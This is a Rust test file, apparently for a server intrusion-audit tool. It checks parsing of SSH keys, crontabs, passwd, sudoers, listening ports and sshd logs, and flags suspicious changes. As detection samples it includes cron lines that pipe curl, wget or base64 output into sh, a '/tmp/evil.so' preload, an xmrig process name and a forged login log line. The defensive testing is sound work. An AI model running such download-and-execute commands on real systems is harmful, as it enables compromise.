use super::attacks::{self, Status};
use super::diff::{self, Stored};
use super::parse::{self, Item, Live};
use super::script;
use super::*;

const T: &str = "0123456789abcdef0123456789abcdef";

fn sec(name: &str, arg: &str, lines: &[&str]) -> Section {
    Section {
        name: name.into(),
        arg: arg.into(),
        lines: lines.iter().map(|s| s.to_string()).collect(),
        cut: false,
    }
}

#[test]
fn a_fake_marker_without_the_token_does_not_open_or_close_a_section() {
    let out = format!(
        "motd\nDZTRACE1 {T}\n@@{T}:sudoers\n@@:end\n@@sudoers\n@@end\nsudoers unchanged\n@@{T}:end\n"
    );
    let sections = split(&out, T).unwrap();
    assert_eq!(sections.len(), 1);
    assert_eq!(sections[0].name, "sudoers");
    assert_eq!(sections[0].lines.len(), 4, "{:?}", sections[0].lines);
}

#[test]
fn a_missing_end_or_start_is_a_failure_not_a_partial_result() {
    let no_end = format!("DZTRACE1 {T}\n@@{T}:uid\n0\n");
    assert_eq!(split(&no_end, T), Err(Fail::Incomplete));
    let no_start = format!("@@{T}:uid\n0\n@@{T}:end\n");
    assert_eq!(split(&no_start, T), Err(Fail::Incomplete));
    assert_eq!(split("x", "short"), Err(Fail::Incomplete));
}

#[test]
fn tokens_are_32_hex_and_differ() {
    let a = new_token().unwrap();
    let b = new_token().unwrap();
    assert!(valid_token(&a) && valid_token(&b));
    assert_ne!(a, b);
    assert!(!valid_token("../../etc"));
}

#[test]
fn scripts_have_no_single_quotes_no_backslashes_and_only_the_token() {
    let scripts = [
        script::traces_script(T, false).unwrap(),
        script::traces_script(T, true).unwrap(),
        script::journal_script(T).unwrap(),
        script::logfile_script(T, false).unwrap(),
        script::logfile_script(T, true).unwrap(),
        script::blocker_script(T, false).unwrap(),
        script::blocker_script(T, true).unwrap(),
    ];
    for s in &scripts {
        assert!(!s.contains('\''), "{s}");
        assert!(!s.contains('\\'), "{s}");
        assert!(!s.contains('`'), "{s}");
        assert!(s.starts_with(&format!("echo DZTRACE1 {T};")));
        assert!(s.ends_with(&format!("echo \"@@{T}:end\"")), "{s}");
    }
    assert!(script::traces_script("bad token", false).is_none());
    let full = &scripts[1];
    assert!(full.contains("/var/spool/cron/crontabs/*") && full.contains("sshd -T"));
    assert!(!scripts[0].contains("sshd -T") && !scripts[0].contains("/var/spool/cron"));
    // Ссылки и особые файлы в ключах не читаются.
    assert!(scripts[0].contains("[ -L \"$f\" ]") && scripts[0].contains("@@0123456789abcdef0123456789abcdef:special"));
}

#[test]
fn the_log_pattern_sees_key_and_interactive_failures() {
    assert!(script::PATTERN.contains("Failed [a-z-]+ for"));
    assert!(script::PATTERN.contains("maximum authentication attempts"));
    assert!(script::PATTERN.contains("Connection closed by (authenticating|invalid) user"));
}

// ───────────────────────────── ключи ─────────────────────────────

// Любой base64 длиннее 8 байт годится для проверки разбора.
const BLOB: &str = "AAAAC3NzaC1lZDI1NTE5AAAAIGFsb25nZW5vdWdoYmxvYmZvcnRlc3Rz";

fn keys_group(files: Vec<Section>) -> Vec<Section> {
    let mut all = vec![sec("keys", "", &[])];
    all.extend(files);
    all
}

#[test]
fn key_flags_come_from_options_and_the_comment_is_never_kept() {
    let sections = keys_group(vec![sec(
        "file",
        "/root/.ssh/authorized_keys",
        &[
            &format!("ssh-ed25519 {BLOB} laptop"),
            &format!("command=\"/bin/sh -c 'x; y'\",from=\"1.2.3.4\" ssh-ed25519 {BLOB}AAAA evil-comment"),
            "# comment",
            "garbage line",
        ],
    )]);
    let live = parse::parse(sections, "root");
    let keys: Vec<&Item> = live.items.iter().filter(|i| i.kind == "key").collect();
    assert_eq!(keys.len(), 2, "{:?}", live.items);
    assert!(keys.iter().all(|k| k.subject.starts_with("root:SHA256:")));
    let flagged = keys.iter().find(|k| k.extra == "command,from").unwrap();
    assert!(flagged.text.as_deref().unwrap().contains("command="));
    let plain = keys.iter().find(|k| k.extra.is_empty()).unwrap();
    assert!(plain.text.is_none(), "комментарий ключа без command= не показывается");
    assert_eq!(live.unparsed, 1, "garbage считается, а не пропускается");
    for item in &live.items {
        assert!(!item.digest.contains("laptop") && !item.extra.contains("laptop"));
    }
}

#[test]
fn a_symlink_or_fifo_in_place_of_authorized_keys_is_a_finding_not_a_read() {
    let sections = keys_group(vec![
        sec("symlink", "/home/alice/.ssh/authorized_keys", &[]),
        sec("special", "/home/bob/.ssh/authorized_keys", &[]),
        sec("unreadable", "/home/carol/.ssh/authorized_keys", &[]),
    ]);
    let live = parse::parse(sections, "root");
    assert!(live.items.iter().any(|i| i.kind == "key_link" && i.subject == "alice"));
    assert!(live.items.iter().any(|i| i.kind == "key_special" && i.subject == "bob"));
    assert!(live.not_checked.contains(&"keys:carol".to_string()));
    assert!(!live.not_checked.contains(&"keys".to_string()));
    let findings = diff::initial_findings(&live, 10);
    assert!(findings.iter().any(|f| f.what == "key_link"));
    assert!(findings.iter().any(|f| f.what == "key_special"));
}

#[test]
fn user_names_from_paths_follow_the_pattern() {
    let sections = keys_group(vec![sec("file", "/home/Bad;Name/.ssh/authorized_keys", &[])]);
    let live = parse::parse(sections, "root");
    assert!(live.items.is_empty());
    assert!(live.unparsed >= 1);
    // И этот файл назван непроверенным, а ключи остальных сверяются.
    assert!(live.not_checked.contains(&"keys:Bad;Name".to_string()), "{:?}", live.not_checked);
    assert!(!live.not_checked.contains(&"keys".to_string()));

    // Имя не латиницей показать как есть нельзя, но и потерять — тоже.
    let live = parse::parse(
        keys_group(vec![sec("file", "/home/иван/.ssh/authorized_keys", &[])]),
        "root",
    );
    assert!(live.items.is_empty());
    assert!(live.not_checked.contains(&"keys:????".to_string()), "{:?}", live.not_checked);

    // Правилу не отвечает и `@`: имя названо, а остальные crontab сверяются.
    let live = parse::parse(
        vec![
            sec("cron", "", &[]),
            sec("file", "/var/spool/cron/crontabs/user@corp", &["* * * * * /tmp/x"]),
        ],
        "root",
    );
    assert!(live.items.is_empty());
    assert!(live.not_checked.contains(&"cron:user@corp".to_string()), "{:?}", live.not_checked);
    assert!(!live.not_checked.contains(&"cron".to_string()));
}

/// Точка и заглавная буква в имени — обычное дело: новый ключ и новая строка
/// cron такого пользователя обязаны стать находкой.
#[test]
fn keys_and_crontabs_of_users_with_dots_and_capitals_are_compared() {
    for user in ["ivan.petrov", "Deploy"] {
        let keys = format!("/home/{user}/.ssh/authorized_keys");
        let cron = format!("/var/spool/cron/crontabs/{user}");
        let live = parse::parse(
            vec![
                sec("keys", "", &[]),
                sec("file", &keys, &[&format!("ssh-ed25519 {BLOB} new")]),
                sec("cron", "", &[]),
                sec("file", &cron, &["* * * * * /tmp/x"]),
            ],
            "root",
        );
        assert_eq!(live.unparsed, 0, "{user}");
        let found = diff::compare(&[], &live, 1).findings;
        assert!(found.iter().any(|f| f.kind == "key" && f.subject.starts_with(&format!("{user}:"))));
        assert!(found.iter().any(|f| f.kind == "cron"), "{user}");
    }
}

/// `/etc/passwd` длиннее предела: сказано, что прочитан не весь; оборванная
/// строка не разбирается, а записи за обрывом не названы пропавшими.
#[test]
fn a_cut_passwd_is_named_partial() {
    let mut s = sec("passwd", "", &["root:x:0:0:root:/root:/bin/bash"]);
    let filler = "svc:x:900:900:some service account:/nonexistent:/usr/sbin/nologin";
    let mut size = 0;
    while size <= PASSWD_LIMIT {
        s.lines.push(filler.to_string());
        size += filler.len() + 1;
    }
    s.lines.push("bob:x:1001:1001::/home/bob:/bin/ba".into());
    s.lines.push(String::new());
    let live = parse::parse(vec![s], "root");
    assert_eq!(live.partial, vec![parse::PASSWD_PARTIAL.to_string()]);
    let names: Vec<&str> = live.items.iter().map(|i| i.subject.as_str()).collect();
    assert_eq!(names, ["root"]);
    let old = vec![stored("account", "zoe", "h")];
    let cmp = diff::compare(&old, &live, 1);
    assert!(cmp.gone.is_empty());
    assert!(cmp.findings.iter().all(|f| f.partial));
    // Длиннее обычного предела файлов, но целиком: видна и последняя запись.
    let mut s = sec("passwd", "", &[]);
    s.lines = vec![filler.to_string(); FILE_LIMIT / filler.len() + 10];
    s.lines.push("bob:x:1001:1001::/home/bob:/bin/bash".into());
    let live = parse::parse(vec![s], "root");
    assert!(live.partial.is_empty());
    assert_eq!(live.items[0].subject, "bob");
    // Короткий файл прочитан целиком.
    let live = parse::parse(vec![sec("passwd", "", &["root:x:0:0:root:/root:/bin/bash"])], "root");
    assert!(live.partial.is_empty());
}

#[test]
fn a_file_over_the_limit_is_partial_not_unchanged() {
    let big: Vec<String> = (0..4000).map(|i| format!("# line number {i:06} padding padding")).collect();
    let mut s = sec("file", "/etc/sudoers", &[]);
    s.lines = big;
    let live = parse::parse(vec![sec("sudoers", "", &[]), s], "root");
    assert!(live.partial.iter().any(|p| p.starts_with("sudoers:")));
    let item = live.items.iter().find(|i| i.kind == "sudoers").unwrap();
    assert_eq!(item.extra, "partial");
}

// ───────────────────────────── прочие разборы ─────────────────────────────

#[test]
fn passwd_keeps_uid_zero_and_login_shells_only() {
    let live = parse::parse(
        vec![sec(
            "passwd",
            "",
            &[
                "root:x:0:0:root:/root:/bin/bash",
                "toor:x:0:0::/root:/bin/sh",
                "daemon:x:1:1::/usr/sbin:/usr/sbin/nologin",
                "alice:x:1000:1000::/home/alice:/bin/bash",
                "broken line",
            ],
        )],
        "root",
    );
    let names: Vec<&str> = live.items.iter().map(|i| i.subject.as_str()).collect();
    assert_eq!(names, ["root", "toor", "alice"]);
    assert_eq!(live.unparsed, 1);
    let red = diff::initial_findings(&live, 1);
    assert_eq!(red.len(), 1);
    assert_eq!((red[0].what.as_str(), red[0].subject.as_str()), ("uid0_extra", "toor"));
}

#[test]
fn ports_parse_strictly_and_keep_the_process_name() {
    let live = parse::parse(
        vec![sec(
            "ports",
            "",
            &[
                "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process",
                "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1,fd=3))",
                "tcp LISTEN 0 128 [::]:80 [::]:*",
                "udp UNCONN 0 0 127.0.0.1:323 0.0.0.0:*",
                "nonsense",
            ],
        )],
        "root",
    );
    let ports: Vec<&Item> = live.items.iter().filter(|i| i.kind == "port").collect();
    assert_eq!(ports.len(), 3);
    assert_eq!(ports[0].subject, "tcp/0.0.0.0:22");
    assert_eq!(ports[0].extra, "sshd");
    assert_eq!(live.unparsed, 1);
}

#[test]
fn cron_lines_are_hashed_and_download_exec_is_flagged() {
    assert!(parse::download_exec("* * * * * root curl -s http://x/y | sh"));
    assert!(parse::download_exec("@reboot wget -qO- x | bash"));
    assert!(parse::download_exec("* * * * * echo aGk= | base64 -d | sh"));
    assert!(!parse::download_exec("0 3 * * * root /usr/bin/backup --all"));
    let live = parse::parse(
        vec![
            sec("cron", "", &[]),
            sec(
                "file",
                "/etc/cron.d/x",
                &["# comment", "", "* * * * * root curl http://a/b | sh", "0 3 * * * root backup"],
            ),
        ],
        "root",
    );
    let crons: Vec<&Item> = live.items.iter().filter(|i| i.kind == "cron").collect();
    assert_eq!(crons.len(), 2);
    assert!(crons.iter().any(|c| c.extra == "dl"));
    assert!(crons.iter().all(|c| c.subject.starts_with("/etc/cron.d/x:")));
}

#[test]
fn preload_and_miners_are_findings_and_a_changed_authkeysfile_too() {
    let live = parse::parse(
        vec![
            sec("preload", "", &["/tmp/evil.so"]),
            sec("ps", "", &["USER %CPU COMMAND", "root 99.0 xmrig", "alice 1.0 bash"]),
            sec("sshd", "", &[]),
            sec("file", "/etc/ssh/sshd_config", &["AuthorizedKeysFile /var/keys/%u", "PermitRootLogin no"]),
        ],
        "root",
    );
    let found: Vec<String> = diff::initial_findings(&live, 5).into_iter().map(|f| f.what).collect();
    assert!(found.contains(&"preload_set".to_string()), "{found:?}");
    assert!(found.contains(&"miner_name".to_string()), "{found:?}");
    assert!(found.contains(&"authkeys_file_custom".to_string()), "{found:?}");
}

/// Заводские значения Debian и RHEL — не находка; всё прочее — находка.
#[test]
fn stock_authorized_keys_files_are_not_an_alarm() {
    for (value, red) in [
        (".ssh/authorized_keys .ssh/authorized_keys2", false),
        (".ssh/authorized_keys", false),
        (".ssh/authorized_keys /etc/keys/%u", true),
        (".ssh/authorized_keys2", true),
    ] {
        let live = parse::parse(
            vec![
                sec("sshd", "", &[]),
                sec("sshd_t", "", &[&format!("authorizedkeysfile {value}")]),
            ],
            "root",
        );
        let found = diff::initial_findings(&live, 1);
        assert_eq!(found.iter().any(|f| f.what == "authkeys_file_custom"), red, "{value}");
    }
}

/// Один ключ дважды с разными параметрами: строка одна, принятая — сходится,
/// перестановка строк ничего не меняет, а смена параметров видна.
#[test]
fn a_key_listed_twice_is_one_item_that_can_be_accepted() {
    let read = |lines: &[&str]| {
        parse::parse(keys_group(vec![sec("file", "/root/.ssh/authorized_keys", lines)]), "root")
    };
    let plain = format!("ssh-ed25519 {BLOB} a");
    let bound = format!("from=\"192.0.2.1\" ssh-ed25519 {BLOB} a");
    let live = read(&[&bound, &plain]);
    assert_eq!(live.items.len(), 1, "{:?}", live.items);
    let kept = stored("key", &live.items[0].subject, &live.items[0].digest);
    assert!(diff::compare(&[kept.clone()], &live, 1).findings.is_empty());
    assert!(diff::compare(&[kept.clone()], &read(&[&plain, &bound]), 1).findings.is_empty());
    let alone = diff::compare(&[kept], &read(&[&plain]), 1).findings;
    assert_eq!(alone[0].change, "changed");
    // Тревожный вариант за обычным не прячется.
    let command = format!("command=\"/tmp/x\" ssh-ed25519 {BLOB} a");
    let red = diff::initial_findings(&read(&[&plain, &command]), 1);
    assert_eq!(red[0].what, "key_command");
    assert!(red[0].text.as_deref().unwrap().contains("command="));
}

// ───────────────────────────── сверка ─────────────────────────────

fn item(kind: &'static str, subject: &str, digest: &str) -> Item {
    Item {
        kind,
        subject: subject.into(),
        digest: digest.into(),
        extra: String::new(),
        text: Some("live line".into()),
    }
}

fn stored(kind: &str, subject: &str, digest: &str) -> Stored {
    Stored {
        kind: kind.into(),
        subject: subject.into(),
        digest: digest.into(),
        extra: String::new(),
        first_seen: 1,
    }
}

#[test]
fn added_and_changed_are_findings_and_gone_is_quiet() {
    let live = Live {
        items: vec![
            item("sudoers", "/etc/sudoers", "new"),
            item("sudoers", "/etc/sudoers.d/x", "h"),
            item("port", "tcp/0.0.0.0:4444", "-"),
        ],
        ..Default::default()
    };
    let old = vec![
        stored("sudoers", "/etc/sudoers", "old"),
        stored("sudoers", "/etc/sudoers.d/x", "h"),
        stored("port", "tcp/0.0.0.0:22", "sshd"),
    ];
    let cmp = diff::compare(&old, &live, 9);
    let got: Vec<(String, &str)> = cmp
        .findings
        .iter()
        .map(|f| (f.subject.clone(), f.change))
        .collect();
    assert_eq!(
        got,
        vec![
            ("tcp/0.0.0.0:4444".to_string(), "added"),
            ("/etc/sudoers".to_string(), "changed"),
        ]
    );
    assert_eq!(cmp.gone.len(), 1);
    assert_eq!(cmp.gone[0].subject, "tcp/0.0.0.0:22");
}

#[test]
fn a_kind_that_could_not_be_read_is_never_reported_as_gone_or_changed() {
    let live = Live {
        items: vec![],
        not_checked: vec!["sudoers".into()],
        ..Default::default()
    };
    let old = vec![stored("sudoers", "/etc/sudoers", "h")];
    let cmp = diff::compare(&old, &live, 1);
    assert!(cmp.findings.is_empty() && cmp.gone.is_empty());
}

#[test]
fn accepting_takes_only_the_listed_items_and_only_if_still_the_same() {
    let live = Live {
        items: vec![item("port", "tcp/0.0.0.0:1", "-"), item("port", "tcp/0.0.0.0:2", "-")],
        ..Default::default()
    };
    let wanted = diff::item_id("port", "tcp/0.0.0.0:1", "-");
    let changed_since = diff::item_id("port", "tcp/0.0.0.0:2", "was-different");
    let got = diff::accept(&[], &live, &[wanted, changed_since.clone()]);
    assert_eq!(got.upsert.len(), 1);
    assert_eq!(got.upsert[0].subject, "tcp/0.0.0.0:1");
    assert_eq!(got.stale, vec![changed_since]);
}

#[test]
fn accepting_a_gone_item_removes_it_only_when_it_is_really_gone() {
    let old = vec![stored("port", "tcp/0.0.0.0:22", "sshd")];
    let gone_id = diff::item_id("port", "tcp/0.0.0.0:22", "gone");
    let live = Live::default();
    let got = diff::accept(&old, &live, &[gone_id.clone()]);
    assert_eq!(got.remove, vec![("port".to_string(), "tcp/0.0.0.0:22".to_string())]);
    let back = Live {
        items: vec![item("port", "tcp/0.0.0.0:22", "sshd")],
        ..Default::default()
    };
    let got = diff::accept(&old, &back, &[gone_id.clone()]);
    assert!(got.remove.is_empty());
    assert_eq!(got.stale, vec![gone_id]);
}

// ───────────────────────────── журнал ─────────────────────────────

const NOW: i64 = 1_798_000_000; // 2026-12-23

fn line(secs_ago: i64, rest: &str) -> String {
    let ts = chrono::DateTime::from_timestamp(NOW - secs_ago, 0)
        .unwrap()
        .format("%Y-%m-%dT%H:%M:%S+0000")
        .to_string();
    format!("{ts} host sshd[1]: {rest}")
}

#[test]
fn the_summary_counts_failures_names_and_addresses_by_the_tail_of_the_line() {
    let lines = vec![
        line(60, "Failed password for invalid user admin from 203.0.113.5 port 4000 ssh2"),
        line(120, "Failed publickey for root from 203.0.113.5 port 4001 ssh2"),
        // Имя, изображающее чужой адрес: настоящий — в хвосте.
        line(180, "Failed password for invalid user x from 198.51.100.9 from 203.0.113.7 port 22 ssh2"),
        line(240, "Connection closed by authenticating user root 203.0.113.5 port 5000 [preauth]"),
        line(250, "Invalid user admin from 203.0.113.5 port 4000"),
        line(300, "Accepted publickey for alice from 192.0.2.10 port 50000 ssh2: ED25519 SHA256:abc"),
        line(8 * 86_400, "Failed password for root from 203.0.113.99 port 1 ssh2"),
    ];
    let s = attacks::summarize(&lines, NOW);
    assert_eq!(s.failed24h, 4);
    assert_eq!(s.failed7d, 4);
    assert_eq!(s.top_addresses[0].ip, "203.0.113.5");
    assert_eq!(s.top_addresses[0].count, 3);
    assert!(s.top_addresses.iter().any(|a| a.ip == "203.0.113.7"));
    assert!(!s.top_addresses.iter().any(|a| a.ip == "198.51.100.9"));
    assert_eq!(s.accepted.len(), 1);
    assert_eq!((s.accepted[0].user.as_str(), s.accepted[0].ip.as_str()), ("alice", "192.0.2.10"));
    assert_eq!(s.status, Status::Ok);
    assert_eq!(s.hourly.len(), 168);
    assert_eq!(s.hourly.iter().sum::<u32>(), 4);
    assert_eq!(s.hourly[167], 4, "всё за последний час");
}

#[test]
fn a_journal_without_our_own_login_is_incomplete_not_zero() {
    let lines = vec![line(60, "Failed password for root from 203.0.113.5 port 1 ssh2")];
    assert_eq!(attacks::summarize(&lines, NOW).status, Status::NoRecords);
    assert_eq!(attacks::summarize(&[], NOW).status, Status::NoRecords);
}

/// Одна попытка — одна запись, хотя строк о ней две.
#[test]
fn a_failed_login_and_the_closing_of_its_connection_count_once() {
    let lines = vec![
        line(100, "Failed password for root from 203.0.113.5 port 4000 ssh2"),
        line(99, "Connection closed by authenticating user root 203.0.113.5 port 4000 [preauth]"),
        line(98, "Failed password for invalid user admin from 203.0.113.5 port 4001 ssh2"),
        line(97, "Connection closed by invalid user admin 203.0.113.5 port 4001 [preauth]"),
        // Соединение без попытки пароля: другой порт, другой адрес.
        line(96, "Connection closed by authenticating user root 203.0.113.5 port 4002 [preauth]"),
        line(95, "Connection closed by authenticating user root 203.0.113.6 port 4000 [preauth]"),
        // Три пароля в одном соединении — три попытки.
        line(94, "Failed password for root from 203.0.113.7 port 1 ssh2"),
        line(93, "Failed password for root from 203.0.113.7 port 1 ssh2"),
        line(92, "Failed password for root from 203.0.113.7 port 1 ssh2"),
        line(91, "Connection closed by authenticating user root 203.0.113.7 port 1 [preauth]"),
    ];
    let s = attacks::summarize(&lines, NOW);
    assert_eq!(s.failed7d, 2 + 2 + 3);
    assert_eq!(s.failed24h, s.failed7d);
    assert_eq!(s.hourly.iter().sum::<u32>(), 7);
    assert_eq!(s.top_names.iter().find(|n| n.name == "admin").unwrap().count, 1);
}

/// Сервер под перебором: строк больше, чем пропускает вывод команды. Скрипт
/// отдаёт последние, сводка по ним есть и помечена неполной.
#[cfg(unix)]
#[test]
fn a_huge_log_is_cut_to_its_newest_part_and_still_shown() {
    let row = line(60, "Failed password for root from 203.0.113.5 port 4000 ssh2");
    let journal = format!("{row}\n").repeat(19_000);
    assert!(journal.len() > crate::commands::ssh::EXEC_OUTPUT_LIMIT);
    let lines = run_journal(&journal);
    assert!(lines.iter().all(|l| l.is_empty() || *l == row), "строки только целые");
    let s = attacks::summarize(&lines, NOW);
    assert!(s.coverage.truncated);
    assert_eq!(s.coverage.lines_unparsed, 0);
    assert_eq!(s.status, Status::Ok);
    assert!(s.failed7d > 4000, "{}", s.failed7d);
}

/// Обрезка пришлась на середину строки, и её остаток похож на запись об удачном
/// входе: до разбора он не доходит.
#[cfg(unix)]
#[test]
fn the_rest_of_a_line_cut_in_the_middle_is_never_an_event() {
    let forged = line(60, "Accepted password for root from 198.51.100.9 port 1 ssh2");
    let failed = |name: &str| line(60, &format!("Failed password for {name} from 203.0.113.5 port 4000 ssh2"));
    let row = failed("root").len() + 1;
    // Последние `BYTES_CAP` байт начинаются ровно с подделки: остаток добирает имя
    // в последней строке.
    let rest = attacks::BYTES_CAP - forged.len() - 1;
    let (rows, extra) = (rest / row - 1, rest % row);
    let mut kept = format!("{forged}\n");
    kept.push_str(&format!("{}\n", failed("root")).repeat(rows));
    kept.push_str(&format!("{}\n", failed(&format!("root{}", "a".repeat(extra)))));
    assert_eq!(kept.len(), attacks::BYTES_CAP);
    let journal = format!("{}{kept}", line(60, "Failed password for invalid user "));

    let s = attacks::summarize(&run_journal(&journal), NOW);
    assert!(s.accepted.is_empty(), "{:?}", s.accepted);
    assert!(s.coverage.truncated);
    assert_eq!(s.failed7d, rows as u64 + 1);
}

/// Короткий журнал первую строку не теряет.
#[cfg(unix)]
#[test]
fn a_short_log_is_read_whole() {
    let journal = format!(
        "{}\n{}\n",
        line(60, "Accepted publickey for alice from 192.0.2.10 port 1 ssh2"),
        line(50, "Failed password for root from 203.0.113.5 port 4000 ssh2"),
    );
    let s = attacks::summarize(&run_journal(&journal), NOW);
    assert_eq!((s.accepted.len(), s.failed7d), (1, 1));
    assert!(!s.coverage.truncated);
}

/// Выполнить скрипт журнала с подставным `journalctl`, который печатает `journal`.
#[cfg(unix)]
fn run_journal(journal: &str) -> Vec<String> {
    use std::os::unix::fs::PermissionsExt;
    let dir = std::env::temp_dir().join(format!("darwaza-log-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("log"), journal).unwrap();
    let fake = dir.join("journalctl");
    std::fs::write(&fake, format!("#!/bin/sh\ncat \"{}\"\n", dir.join("log").display())).unwrap();
    std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).unwrap();
    let path = std::env::var("PATH").unwrap_or_default();
    let out = std::process::Command::new("/bin/sh")
        .arg("-c")
        .arg(script::journal_script(T).unwrap())
        .env("PATH", format!("{}:{path}", dir.display()))
        .output()
        .unwrap();
    std::fs::remove_dir_all(&dir).ok();
    assert!(out.stdout.len() < crate::commands::ssh::EXEC_OUTPUT_LIMIT, "{}", out.stdout.len());
    let sections = split(&String::from_utf8(out.stdout).unwrap(), T).unwrap();
    attacks::body(&sections, "journal").unwrap().to_vec()
}

#[test]
fn lines_from_other_programs_and_garbage_are_unparsed_not_counted() {
    let lines = vec![
        "2026-12-23T10:00:00+0000 host sudo[1]: pam_unix(sudo:auth): authentication failure; user=x".to_string(),
        "garbage".to_string(),
        line(10, "Failed password for root from not-an-ip port 1 ssh2"),
    ];
    let s = attacks::summarize(&lines, NOW);
    assert_eq!(s.failed7d, 0);
    assert_eq!(s.coverage.lines_unparsed, 3);
}

#[test]
fn syslog_and_offset_timestamps_are_understood() {
    let lines = vec![
        "2026-12-23T15:00:00.123456+05:00 h sshd[2]: Failed password for root from 203.0.113.5 port 1 ssh2".to_string(),
        "Dec 23 10:00:00 h sshd[2]: Failed password for root from 203.0.113.6 port 1 ssh2".to_string(),
    ];
    let s = attacks::summarize(&lines, 1_798_030_000);
    assert_eq!(s.failed7d, 2, "{:?}", s.coverage);
}

#[test]
fn journal_access_is_decided_by_exact_group_names() {
    let make = |groups: &str, uid: &str| {
        vec![sec("uid", "", &[uid]), sec("groups", "", &[groups])]
    };
    assert!(attacks::can_read_journal(&make("alice adm", "1000")));
    assert!(attacks::can_read_journal(&make("alice systemd-journal", "1000")));
    assert!(attacks::can_read_journal(&make("alice", "0")));
    assert!(!attacks::can_read_journal(&make("alice systemd-journal-remote", "1000")));
    assert!(!attacks::can_read_journal(&make("web-adm", "1000")));
}

#[test]
fn the_blocker_and_the_lastb_counter_are_read_strictly() {
    let (b, lastb) = attacks::parse_blocker(&[
        sec("svc", "", &["fail2ban active", "sshguard inactive"]),
        sec("f2b", "", &["Status for the jail: sshd", "   `- Currently banned:\t5", "Currently banned:\t7"]),
        sec("lastb", "", &["1234"]),
    ]);
    assert_eq!((b.kind, b.active, b.banned), ("fail2ban", true, Some(5)));
    assert_eq!(lastb, Some(1234));
    let (b, _) = attacks::parse_blocker(&[sec("svc", "", &["fail2ban inactive", "sshguard inactive"])]);
    assert_eq!(b.kind, "none");
    let (b, _) = attacks::parse_blocker(&[sec("svc", "", &["fail2ban ", "sshguard "])]);
    assert_eq!(b.kind, "unknown");
}

#[test]
fn one_unreadable_keys_file_does_not_switch_off_the_others() {
    let sections = keys_group(vec![
        sec("unreadable", "/home/carol/.ssh/authorized_keys", &[]),
        sec("file", "/root/.ssh/authorized_keys", &[&format!("ssh-ed25519 {BLOB} a")]),
    ]);
    let live = parse::parse(sections, "root");
    let old = vec![stored("key", "carol:SHA256:x", "h")];
    // Ключ carol не сверяется (и не «пропал»), ключ root — новый.
    let cmp = diff::compare(&old, &live, 1);
    assert!(cmp.gone.is_empty());
    assert_eq!(cmp.findings.len(), 1);
    assert!(cmp.findings[0].subject.starts_with("root:"));
}

#[test]
fn an_unknown_key_line_and_cert_authority_are_findings() {
    let sections = keys_group(vec![sec(
        "file",
        "/root/.ssh/authorized_keys",
        &[
            "weird-type-key AAAAxyz comment",
            &format!("cert-authority ssh-ed25519 {BLOB} ca"),
        ],
    )]);
    let live = parse::parse(sections, "root");
    assert!(live.items.iter().any(|i| i.kind == "key_raw"));
    let ca = live.items.iter().find(|i| i.kind == "key").unwrap();
    assert!(ca.extra.contains("cert"));
    let findings = diff::initial_findings(&live, 1);
    assert!(findings.iter().any(|f| f.what == "key_command"), "cert-authority — красный признак");
    let cmp = diff::compare(&[], &live, 1);
    assert!(cmp.findings.iter().any(|f| f.kind == "key_raw"));
}

#[test]
fn red_items_stay_out_of_the_first_snapshot_so_they_keep_being_findings() {
    let mut red = item("account", "toor", "d");
    red.extra = "uid=0;shell".into();
    assert!(diff::is_red(&red));
    assert!(!diff::is_red(&item("port", "22", "d")));
    // Снимка с этой строкой нет: сверка видит её «добавленной», пока её не примут.
    let live = Live {
        items: vec![red],
        ..Default::default()
    };
    assert_eq!(diff::compare(&[], &live, 1).findings.len(), 1);
}

#[test]
fn the_syslog_zone_offset_is_applied() {
    let sec_tz = vec![sec("tz", "", &["+0500"])];
    assert_eq!(attacks::tz_offset(&sec_tz), 5 * 3600);
    assert_eq!(attacks::tz_offset(&[sec("tz", "", &["-0330"])]), -(3 * 3600 + 1800));
    assert_eq!(attacks::tz_offset(&[sec("tz", "", &["garbage"])]), 0);
    assert_eq!(attacks::tz_offset(&[]), 0);
    // 10:00 местного при +05:00 — 05:00 UTC; «сейчас» 05:30 UTC: строка не из будущего.
    let now = chrono::NaiveDate::from_ymd_opt(2026, 12, 23)
        .unwrap()
        .and_hms_opt(5, 30, 0)
        .unwrap()
        .and_utc()
        .timestamp();
    let lines = vec!["Dec 23 10:00:00 h sshd[2]: Failed password for root from 203.0.113.6 port 1 ssh2".to_string()];
    assert_eq!(attacks::summarize_tz(&lines, now, 5 * 3600).failed24h, 1);
}

#[test]
fn a_line_over_the_limit_makes_the_file_partial() {
    let long = "a".repeat(5000);
    let out = format!(
        "DZTRACE1 {T}\n@@{T}:keys\n@@{T}:file /root/.ssh/authorized_keys\n{long}\n@@{T}:end\n"
    );
    let sections = split(&out, T).unwrap();
    assert!(sections.iter().any(|s| s.cut));
    let live = parse::parse(sections, "root");
    assert!(live.partial.contains(&"keys:root".to_string()), "{:?}", live.partial);
}

#[test]
fn a_set_authorizedkeyscommand_or_trusted_ca_is_red_but_none_is_not() {
    let mut set = item("sshd_value", "authorizedkeyscommand", "d");
    set.extra = "/usr/local/bin/keys %u".into();
    assert!(diff::is_red(&set));
    let mut ca = item("sshd_value", "trustedusercakeys", "d");
    ca.extra = "/etc/ssh/ca.pub".into();
    assert!(diff::is_red(&ca));
    let mut none = item("sshd_value", "authorizedkeyscommand", "d");
    none.extra = "none".into();
    assert!(!diff::is_red(&none));
}
